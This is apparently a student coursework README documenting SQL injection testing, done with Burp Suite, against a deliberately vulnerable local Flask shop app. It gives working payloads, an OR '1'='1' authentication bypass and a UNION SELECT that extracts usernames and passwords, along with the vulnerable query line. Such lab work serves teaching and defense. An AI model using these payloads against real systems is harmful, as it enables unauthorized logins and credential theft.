# Task D: Dynamic Analysis and Exploit Development

This folder holds the original, unfixed version of the Flask shop app (the same app used in Task C, before its fixes) and the evidence of two SQL injection attacks against it, found with Burp Suite Community Edition.

## Files

| Path | What it is |
|---|---|
| `webapp/` | The original vulnerable app, as given in the module files (`webapp.zip`). It is a separate copy from `task-c/`, which is the fixed version |
| `docs/task-d-evidence/` | Screenshots of the attacks, listed below |

## How to run the app

```bash
cd webapp
pip install flask
flask run
```

Then open http://127.0.0.1:5000/.

## The flaw

`app.py`, line 140, in the `/login` route:

```python
query = f"SELECT * FROM users WHERE username = '{username}' AND password = '{password}'"
```

The username and password are put straight into the SQL text with an f-string. Nothing checks or escapes them. This is an SQL injection flaw (MITRE, n.d., [CWE-89](https://cwe.mitre.org/data/definitions/89.html)).

## Method

I set up Burp Suite CE as a proxy and opened the app through Burp's built-in browser, following the method for testing SQL injection in the OWASP Web Security Testing Guide (OWASP Foundation, n.d.). I first sent a normal login (`username=test&password=123`) to see the request shape. I then intercepted the login request and changed the body in two ways, to show two different attacks on the same flaw.

## Attack 1: Authentication bypass

I changed the request body to:

```
username=admin' OR '1'='1&password=anything
```

The query becomes:

```sql
SELECT * FROM users WHERE username = 'admin' OR '1'='1' AND password = 'anything'
```

`'1'='1'` is always true, so the query returns the `admin` row with any password. The app logged me in as `admin` and showed the Admin Panel and Add a Product links.

## Attack 2: Data theft with UNION

A bypass only gets me in. A UNION attack reads data straight out of the database (PortSwigger, n.d.). I changed the body to:

```
username=zzz' UNION SELECT 1,username||'~'||password,3,4,5,6 FROM users-- -&password=anything
```

The query becomes:

```sql
SELECT * FROM users WHERE username = 'zzz' UNION SELECT 1,username||'~'||password,3,4,5,6 FROM users-- ' AND password = 'anything'
```

The first part finds no user. The `UNION SELECT` adds a second query that reads from the `users` table. The `users` table has six columns, so the UNION has six values. I put `username||'~'||password` in the second value, because the app shows the second column as the logged-in name and in the `Set-Cookie` header. The `-- -` turns the rest of the line into a comment.

The response header was:

```
Set-Cookie: username=admin~password
```

So the attack pulled the admin password `password` out of the database, without any login. The same payload would read any column of any table.

## Evidence

| File | What it shows |
|---|---|
| `task-d-04-vulnerable-login-code.png` | The vulnerable code in `app.py`, lines 133 to 150 |
| `task-d-01-sqli-edited-request.png` | Attack 1: the edited request with the `OR '1'='1` payload |
| `task-d-02-sqli-response-setcookie.png` | Attack 1: the response, `302` with `Set-Cookie: username=admin` |
| `task-d-03-login-bypass-result.png` | Attack 1: the result page, logged in as `admin` with the Admin Panel link |
| `task-d-06-union-request.png` | Attack 2: the edited request with the UNION payload |
| `task-d-07-union-response-password-extracted.png` | Attack 2: the response, `Set-Cookie: username=admin~password`, the stolen password |
| `task-d-05-http-history.png` | Burp's HTTP history, showing the edited `POST /login` requests |

## Impact

Attack 1 is a login bypass that reaches the `admin` account, so the attacker also gets the Admin Panel and can add products. Attack 2 is worse. It reads the password column of every user, so the attacker can steal all accounts, not just use one. This links to Task B threats T1 (password guessing, Spoofing), T20 (normal user opens admin pages, Elevation of privilege) and T3 (readable passwords, Information disclosure). It also links to Task C, which found the same flaw by reading the source code, with Semgrep's `tainted-sql-string` rule.

## Limits of the tool and the method

- **Burp CE has no scanner.** The automated scanner is in the Pro version only. I found and built every payload by hand. Task C's Semgrep scanned all files on its own. Dynamic testing with Burp CE is slower and can miss an endpoint that the tester does not try.
- **A test only proves what it tries.** I confirmed the `/login` route. The routes `/product`, `/edit` and `/delete` take the id through Flask's `<int:...>` converter, so they only accept whole numbers and block injection there. The `username` cookie and the register form were not tested in full, so they may hold more flaws.
- **Dynamic testing shows a flaw is real, but not where it is.** It proves the flaw works at run time, which is stronger evidence than a static warning. But it does not point to the exact line. I used the source from Task C to know where to attack. Static and dynamic testing work best together: static says where, dynamic proves it is real.
- **Local only.** The app ran on `127.0.0.1`. No real or remote system was tested.

## Sources

- MITRE. (n.d.). *CWE-89: Improper neutralization of special elements used in an SQL command ('SQL injection')*. https://cwe.mitre.org/data/definitions/89.html
- OWASP Foundation. (n.d.). *Testing for SQL injection*. OWASP Web Security Testing Guide. https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection
- PortSwigger. (n.d.). *SQL injection UNION attacks*. https://portswigger.net/web-security/sql-injection/union-attacks
